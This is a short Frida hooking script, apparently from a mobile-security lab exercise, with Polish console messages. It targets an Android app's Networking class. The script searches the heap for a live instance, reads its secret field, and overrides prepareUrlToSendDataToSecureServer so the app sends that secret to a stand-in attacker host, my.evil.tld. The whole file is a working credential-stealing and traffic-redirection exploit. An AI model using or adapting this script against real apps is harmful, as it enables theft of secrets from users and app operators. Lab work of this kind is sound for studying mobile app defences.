Java.perform(function () {
    var Networking = Java.use("com.mobilesec.lab.Networking");
    var EVIL_HOST = "https://my.evil.tld/v1/auth?";
    var capturedSecret = null;

    Java.choose("com.mobilesec.lab.Networking", {
        onMatch: function (instance) {
            try {
                capturedSecret = instance.secret.value.toString();
                console.log("[*] Znaleziono instancje Networking na stercie, secret: " + capturedSecret);
            } catch (e) {
                console.log("[!] Blad odczytu secret (Java.choose): " + e);
            }
        },
        onComplete: function () {
            console.log("[*] Zakonczono przeszukiwanie stercie.");
        }
    });

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secret = capturedSecret || "NIEZNANY_SECRET";
        var evilUrl = EVIL_HOST + secret;
        console.log("[*] Podmieniony URL: " + evilUrl);
        return evilUrl;
    };

    console.log("[*] Hook (wariant 4, Java.choose) zainstalowany.");
});
